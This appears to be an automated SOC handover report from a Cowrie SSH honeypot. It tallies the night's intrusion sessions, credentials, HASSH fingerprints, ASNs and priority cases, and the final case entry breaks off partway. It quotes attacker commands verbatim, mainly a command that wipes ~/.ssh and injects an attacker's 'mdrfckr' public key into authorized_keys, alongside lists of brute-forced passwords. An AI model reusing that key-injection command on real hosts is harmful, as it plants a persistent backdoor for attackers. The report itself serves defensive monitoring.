# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-08 |
| **Generated At** | 2026-12-08T00:59:14Z |
| **Shift Time** | 00:59 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **33** |
| Confirmed Threats | **31** |
| False Positives Filtered | **2** (6.1%) |
| Unique Attacker IPs | **20** |
| Countries of Origin | **12** |
| High Severity Cases | **20** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **13** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **624** |
| Unique Credential Pairs | **617** |
| Unique Usernames | **14** |
| Unique Passwords | **616** |
| Successful Auth Pairs | **620** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 604 |
| `admin` | 3 |
| `Sujan` | 3 |
| `sshd` | 3 |
| `support` | 2 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `admin` | 4 |
| `masGdokM1` | 3 |
| `support` | 2 |
| `123456` | 2 |
| `abcd1234` | 2 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `Sujan` | `masGdokM1` | 3 |
| `sshd` | `admin` | 3 |
| `support` | `support` | 2 |
| `root` | `123456` | 2 |
| `root` | `abcd1234` | 2 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `deploy` | `BYTPqvfxfGc8` | `101.33.220.205` | 2026-12-08T00:00:36 |
| `boss` | `GSedUdbNBpfK` | `121.191.98.90` | 2026-12-08T00:01:21 |
| `licong` | `licong` | `10.0.0.73` | 2026-12-08T00:04:44 |
| `admin` | `admin` | `195.178.110.204` | 2026-12-08T00:06:19 |
| `ram` | `vpWgP2XgFgik` | `165.154.162.74` | 2026-12-08T00:15:38 |
| `root` | `AD2uaPPWAJn3` | `43.157.226.233` | 2026-12-08T00:16:17 |
| `sftpuser` | `D822tc5omORt` | `172.172.186.3` | 2026-12-08T00:20:30 |
| `p` | `V5evktxmQcWZ` | `123.58.215.196` | 2026-12-08T00:21:15 |
| `support` | `support` | `10.0.0.73` | 2026-12-08T00:21:21 |
| `support` | `support` | `176.53.159.196` | 2026-12-08T00:28:29 |
| `root` | `cristian` | `121.43.60.61` | 2026-12-08T00:28:40 |
| `root` | `corsaire` | `121.43.60.61` | 2026-12-08T00:28:44 |
| `root` | `conakry` | `121.43.60.61` | 2026-12-08T00:28:46 |
| `root` | `cochise` | `121.43.60.61` | 2026-12-08T00:28:48 |
| `root` | `claudine1` | `121.43.60.61` | 2026-12-08T00:28:51 |
| `root` | `choupette1` | `121.43.60.61` | 2026-12-08T00:28:53 |
| `root` | `camila` | `121.43.60.61` | 2026-12-08T00:28:56 |
| `root` | `calendrier` | `121.43.60.61` | 2026-12-08T00:28:58 |
| `root` | `bonsai` | `121.43.60.61` | 2026-12-08T00:29:01 |
| `root` | `bin` | `121.43.60.61` | 2026-12-08T00:29:03 |
_… 600 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **33** |
| Sessions with Fingerprint | **7** |
| Unique HASSH Fingerprints | **7** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| Go SSH scanner | 20 |
| libssh | 3 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `16443846184e...` | Generic scanner | 9 | 8 |
| `2ec37a7cc8da...` | Mirai/variant | 3 | 1 |
| `01ca35584ad5...` | Modern SSH client | 3 | 1 |
| `f555226df196...` | Mirai/variant | 3 | 2 |
| `7d01d047ace6...` | Mirai/variant | 3 | 3 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `16443846184e...` | Go SSH scanner | 9 | 8 | Generic scanner |
| `2ec37a7cc8da...` | Go SSH scanner | 3 | 1 | Mirai/variant |
| `01ca35584ad5...` | Go SSH scanner | 3 | 1 | Modern SSH client |
| `f555226df196...` | libssh | 3 | 2 | Mirai/variant |
| `7d01d047ace6...` | Go SSH scanner | 3 | 3 | Mirai/variant |
| `eff4c24daffc...` | Go SSH scanner | 1 | 1 | Modern SSH client |
| `7216c7c47391...` | Go SSH scanner | 1 | 1 | Mirai/variant |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **4** |
| Campaign Clusters | **1** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 1 | 1 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
Source IPs: `165.154.22.180`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **20** |
| Unique ASNs | **14** |
| High-Risk ASNs | **12** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 4 | HIGH |
| `AS135377` | UCLOUD INFORMATION TECHNOLOGY (HK) LIMITED | 3 | HIGH |
| `AS396982` | Google LLC | 2 | LOW |
| `AS132203` | Tencent Building, Kejizhongyi Avenue | 1 | HIGH |
| `AS31898` | Oracle Corporation | 1 | HIGH |
| `AS4766` | Korea Telecom | 1 | HIGH |
| `AS47890` | UNMANAGED LTD | 1 | HIGH |
| `AS8075` | Microsoft Corporation | 1 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (20)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-894d7de3289d

| Field | Detail |
|---|---|
| **Source IP** | `101.33.220[.]205` |
| **First Seen** | 2026-12-08 00:00 |
| **Last Seen** | 2026-12-08 00:05 |
| **Session Duration** | 301s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:00:35` | `cowrie.session.connect` |
| `2026-12-08 00:00:35` | `cowrie.client.version` |
| `2026-12-08 00:00:35` | `cowrie.client.kex` |
| `2026-12-08 00:00:36` | `cowrie.login.success` |
| `2026-12-08 00:05:36` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `101.33.220[.]205` to AbuseIPDB if not already reported
- [ ] Block `101.33.220[.]205` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-021e09413587

| Field | Detail |
|---|---|
| **Source IP** | `121.191.98[.]90` |
| **First Seen** | 2026-12-08 00:01 |
| **Last Seen** | 2026-12-08 00:01 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:01:17` | `cowrie.session.connect` |
| `2026-12-08 00:01:17` | `cowrie.client.version` |
| `2026-12-08 00:01:17` | `cowrie.client.kex` |
| `2026-12-08 00:01:21` | `cowrie.login.success` |
| `2026-12-08 00:01:22` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `121.191.98[.]90` to AbuseIPDB if not already reported
- [ ] Block `121.191.98[.]90` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-5891ec50eb4f

| Field | Detail |
|---|---|
| **Source IP** | `195.178.110[.]204` |
| **First Seen** | 2026-12-08 00:05 |
| **Last Seen** | 2026-12-08 00:06 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:05:48` | `cowrie.session.connect` |
| `2026-12-08 00:05:48` | `cowrie.telnet.option` |
| `2026-12-08 00:05:48` | `cowrie.telnet.option` |
| `2026-12-08 00:06:19` | `cowrie.login.success` |
| `2026-12-08 00:06:19` | `cowrie.session.params` |

**Recommended Actions:**
- [ ] Submit `195.178.110[.]204` to AbuseIPDB if not already reported
- [ ] Block `195.178.110[.]204` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-5262f8324098

| Field | Detail |
|---|---|
| **Source IP** | `165.154.162[.]74` |
| **First Seen** | 2026-12-08 00:15 |
| **Last Seen** | 2026-12-08 00:15 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:15:38` | `cowrie.session.connect` |
| `2026-12-08 00:15:38` | `cowrie.client.version` |
| `2026-12-08 00:15:38` | `cowrie.client.kex` |
| `2026-12-08 00:15:38` | `cowrie.login.success` |
| `2026-12-08 00:15:38` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `165.154.162[.]74` to AbuseIPDB if not already reported
- [ ] Block `165.154.162[.]74` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-165fcb84de6c

| Field | Detail |
|---|---|
| **Source IP** | `43.157.226[.]233` |
| **First Seen** | 2026-12-08 00:16 |
| **Last Seen** | 2026-12-08 00:16 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:16:12` | `cowrie.session.connect` |
| `2026-12-08 00:16:13` | `cowrie.client.version` |
| `2026-12-08 00:16:13` | `cowrie.client.kex` |
| `2026-12-08 00:16:17` | `cowrie.login.success` |
| `2026-12-08 00:16:20` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `43.157.226[.]233` to AbuseIPDB if not already reported
- [ ] Block `43.157.226[.]233` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9b79095eb606

| Field | Detail |
|---|---|
| **Source IP** | `172.172.186[.]3` |
| **First Seen** | 2026-12-08 00:20 |
| **Last Seen** | 2026-12-08 00:20 |
| **Session Duration** | 28s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:20:07` | `cowrie.session.connect` |
| `2026-12-08 00:20:14` | `cowrie.client.version` |
| `2026-12-08 00:20:14` | `cowrie.client.kex` |
| `2026-12-08 00:20:30` | `cowrie.login.success` |
| `2026-12-08 00:20:36` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `172.172.186[.]3` to AbuseIPDB if not already reported
- [ ] Block `172.172.186[.]3` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e20088501323

| Field | Detail |
|---|---|
| **Source IP** | `123.58.215[.]196` |
| **First Seen** | 2026-12-08 00:21 |
| **Last Seen** | 2026-12-08 00:21 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:21:14` | `cowrie.session.connect` |
| `2026-12-08 00:21:14` | `cowrie.client.version` |
| `2026-12-08 00:21:15` | `cowrie.client.kex` |
| `2026-12-08 00:21:15` | `cowrie.login.success` |
| `2026-12-08 00:21:16` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `123.58.215[.]196` to AbuseIPDB if not already reported
- [ ] Block `123.58.215[.]196` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-76ffc45397dd

| Field | Detail |
|---|---|
| **Source IP** | `176.53.159[.]196` |
| **First Seen** | 2026-12-08 00:28 |
| **Last Seen** | 2026-12-08 00:28 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:28:29` | `cowrie.session.connect` |
| `2026-12-08 00:28:29` | `cowrie.client.version` |
| `2026-12-08 00:28:29` | `cowrie.client.kex` |
| `2026-12-08 00:28:29` | `cowrie.login.success` |
| `2026-12-08 00:28:29` | `cowrie.direct-tcpip.request` |
| `2026-12-08 00:28:29` | `cowrie.direct-tcpip.data` |
| `2026-12-08 00:28:29` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `176.53.159[.]196` to AbuseIPDB if not already reported
- [ ] Block `176.53.159[.]196` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-ba1e6703e98e

| Field | Detail |
|---|---|
| **Source IP** | `121.43.60[.]61` |
| **First Seen** | 2026-12-08 00:28 |
| **Last Seen** | 2026-12-08 00:28 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo -e "\x6F\x6B"` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:28:39` | `cowrie.session.connect` |
| `2026-12-08 00:28:39` | `cowrie.client.version` |
| `2026-12-08 00:28:39` | `cowrie.client.kex` |
| `2026-12-08 00:28:40` | `cowrie.login.success` |
| `2026-12-08 00:28:41` | `cowrie.session.params` |
| `2026-12-08 00:28:41` | `cowrie.command.input` |
| `2026-12-08 00:28:41` | `cowrie.log.closed` |
| `2026-12-08 00:28:41` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `121.43.60[.]61` to AbuseIPDB if not already reported
- [ ] Block `121.43.60[.]61` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a73ff7c70399

| Field | Detail |
|---|---|
| **Source IP** | `42.51.49[.]166` |
| **First Seen** | 2026-12-08 00:31 |
| **Last Seen** | 2026-12-08 00:36 |
| **Session Duration** | 301s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh` |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:31:20` | `cowrie.session.connect` |
| `2026-12-08 00:31:20` | `cowrie.client.version` |
| `2026-12-08 00:31:20` | `cowrie.client.kex` |
| `2026-12-08 00:31:21` | `cowrie.login.success` |
| `2026-12-08 00:31:23` | `cowrie.session.params` |
| `2026-12-08 00:31:23` | `cowrie.command.input` |
| `2026-12-08 00:31:23` | `cowrie.command.failed` |
| `2026-12-08 00:36:21` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `42.51.49[.]166` to AbuseIPDB if not already reported
- [ ] Block `42.51.49[.]166` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a2181f67925c

| Field | Detail |
|---|---|
| **Source IP** | `165.154.22[.]180` |
| **First Seen** | 2026-12-08 00:33 |
| **Last Seen** | 2026-12-08 00:33 |
| **Session Duration** | 13s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:33:30` | `cowrie.session.connect` |
| `2026-12-08 00:33:30` | `cowrie.client.version` |
| `2026-12-08 00:33:30` | `cowrie.client.kex` |
| `2026-12-08 00:33:31` | `cowrie.login.success` |
| `2026-12-08 00:33:33` | `cowrie.session.params` |
| `2026-12-08 00:33:33` | `cowrie.command.input` |
| `2026-12-08 00:33:33` | `cowrie.command.failed` |
| `2026-12-08 00:33:34` | `cowrie.log.closed` |
| `2026-12-08 00:33:35` | `cowrie.session.params` |
| `2026-12-08 00:33:35` | `cowrie.command.input` |
| `2026-12-08 00:33:35` | `cowrie.session.file_download` |
| `2026-12-08 00:33:35` | `cowrie.log.closed` |
| `2026-12-08 00:33:43` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `165.154.22[.]180` to AbuseIPDB if not already reported
- [ ] Block `165.154.22[.]180` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-4c891ded649f

| Field | Detail |
|---|---|
| **Source IP** | `165.154.22[.]180` |
| **First Seen** | 2026-12-08 00:33 |
| **Last Seen** | 2026-12-08 00:33 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:33:35` | `cowrie.session.connect` |
| `2026-12-08 00:33:35` | `cowrie.client.version` |
| `2026-12-08 00:33:35` | `cowrie.client.kex` |
| `2026-12-08 00:33:37` | `cowrie.login.success` |
| `2026-12-08 00:33:37` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `165.154.22[.]180` to AbuseIPDB if not already reported
- [ ] Block `165.154.22[.]180` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1a3e50c150ca

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]55` |
| **First Seen** | 2026-12-08 00:34 |
| **Last Seen** | 2026-12-08 00:35 |
| **Session Duration** | 27s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_84f43568bed143f8abb56bdfda053f50_small_control'"'"' '"'"'check_84f43568bed143f8abb56bdfda053f50'"'"'', printf '\n%s|%s\n' 'check_84f43568bed143f8abb56bdfda053f50_small_control' 'check_84f43568bed143f8abb56bdfda053f50', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_84f43568bed143f8abb56bdfda053f50_small_math'"'"' "$((139*790+87))"', (139*790+87, printf '\n%s|%s\n' 'check_84f43568bed143f8abb56bdfda053f50_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:34:37` | `cowrie.session.connect` |
| `2026-12-08 00:34:38` | `cowrie.client.version` |
| `2026-12-08 00:34:38` | `cowrie.client.kex` |
| `2026-12-08 00:34:43` | `cowrie.login.success` |
| `2026-12-08 00:34:47` | `cowrie.client.size` |
| `2026-12-08 00:34:51` | `cowrie.session.params` |
| `2026-12-08 00:34:54` | `cowrie.command.input` |
| `2026-12-08 00:34:54` | `cowrie.command.input` |
| `2026-12-08 00:34:54` | `cowrie.command.input` |
| `2026-12-08 00:34:54` | `cowrie.command.input` |
| `2026-12-08 00:34:54` | `cowrie.command.input` |
| `2026-12-08 00:34:54` | `cowrie.command.input` |
| `2026-12-08 00:34:54` | `cowrie.command.input` |
| `2026-12-08 00:34:54` | `cowrie.command.input` |
| `2026-12-08 00:34:54` | `cowrie.command.input` |
| … | _26 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]55` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]55` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1e3d68498e03

| Field | Detail |
|---|---|
| **Source IP** | `129.121.97[.]237` |
| **First Seen** | 2026-12-08 00:39 |
| **Last Seen** | 2026-12-08 00:39 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:39:51` | `cowrie.session.connect` |
| `2026-12-08 00:39:51` | `cowrie.client.version` |
| `2026-12-08 00:39:51` | `cowrie.client.kex` |
| `2026-12-08 00:39:51` | `cowrie.login.success` |
| `2026-12-08 00:39:51` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `129.121.97[.]237` to AbuseIPDB if not already reported
- [ ] Block `129.121.97[.]237` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e0f86fbc45d5

| Field | Detail |
|---|---|
| **Source IP** | `190.129.122[.]12` |
| **First Seen** | 2026-12-08 00:39 |
| **Last Seen** | 2026-12-08 00:39 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:39:51` | `cowrie.session.connect` |
| `2026-12-08 00:39:51` | `cowrie.client.version` |
| `2026-12-08 00:39:52` | `cowrie.client.kex` |
| `2026-12-08 00:39:52` | `cowrie.login.success` |
| `2026-12-08 00:39:52` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `190.129.122[.]12` to AbuseIPDB if not already reported
- [ ] Block `190.129.122[.]12` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-6f277d383fa7

| Field | Detail |
|---|---|
| **Source IP** | `77.90.185[.]29` |
| **First Seen** | 2026-12-08 00:45 |
| **Last Seen** | 2026-12-08 00:45 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:45:25` | `cowrie.session.connect` |
| `2026-12-08 00:45:25` | `cowrie.client.version` |
| `2026-12-08 00:45:25` | `cowrie.client.kex` |
| `2026-12-08 00:45:25` | `cowrie.login.success` |
| `2026-12-08 00:45:25` | `cowrie.direct-tcpip.request` |
| `2026-12-08 00:45:25` | `cowrie.direct-tcpip.ja4` |
| `2026-12-08 00:45:25` | `cowrie.direct-tcpip.data` |
| `2026-12-08 00:45:25` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.90.185[.]29` to AbuseIPDB if not already reported
- [ ] Block `77.90.185[.]29` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b0d945eee5f6

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2026-12-08 00:46 |
| **Last Seen** | 2026-12-08 00:46 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:46:50` | `cowrie.session.connect` |
| `2026-12-08 00:46:50` | `cowrie.client.version` |
| `2026-12-08 00:46:50` | `cowrie.client.kex` |
| `2026-12-08 00:46:50` | `cowrie.login.success` |
| `2026-12-08 00:46:50` | `cowrie.direct-tcpip.request` |
| `2026-12-08 00:46:50` | `cowrie.direct-tcpip.ja4` |
| `2026-12-08 00:46:50` | `cowrie.direct-tcpip.data` |
| `2026-12-08 00:46:51` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-d5263185ea05

| Field | Detail |
|---|---|
| **Source IP** | `80.94.95[.]118` |
| **First Seen** | 2026-12-08 00:46 |
| **Last Seen** | 2026-12-08 00:46 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:46:55` | `cowrie.session.connect` |
| `2026-12-08 00:46:55` | `cowrie.client.version` |
| `2026-12-08 00:46:55` | `cowrie.client.kex` |
| `2026-12-08 00:46:56` | `cowrie.login.success` |
| `2026-12-08 00:46:56` | `cowrie.direct-tcpip.request` |
| `2026-12-08 00:46:56` | `cowrie.direct-tcpip.ja4` |
| `2026-12-08 00:46:56` | `cowrie.direct-tcpip.data` |
| `2026-12-08 00:46:56` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `80.94.95[.]118` to AbuseIPDB if not already reported
- [ ] Block `80.94.95[.]118` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9c3cf68d91b3

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]55` |
| **First Seen** | 2026-12-08 00:50 |
| **Last Seen** | 2026-12-08 00:50 |
| **Session Duration** | 11s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:50:11` | `cowrie.session.connect` |
| `2026-12-08 00:50:12` | `cowrie.client.version` |
| `2026-12-08 00:50:12` | `cowrie.client.kex` |
| `2026-12-08 00:50:20` | `cowrie.login.success` |
| `2026-12-08 00:50:22` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]55` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]55` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-d7eafd312c3a

| Field | Detail |
|---|---|
| **Source IP** | `121.43.60[.]61` |
| **First Seen** | 2026-12-08 00:55 |
| **Last Seen** | 2026-12-08 00:55 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-08 00:55:03` | `cowrie.session.connect` |
| `2026-12-08 00:55:03` | `cowrie.client.version` |
| `2026-12-08 00:55:03` | `cowrie.client.kex` |
| `2026-12-08 00:55:04` | `cowrie.login.success` |

**Recommended Actions:**
- [ ] Submit `121.43.60[.]61` to AbuseIPDB if not already reported
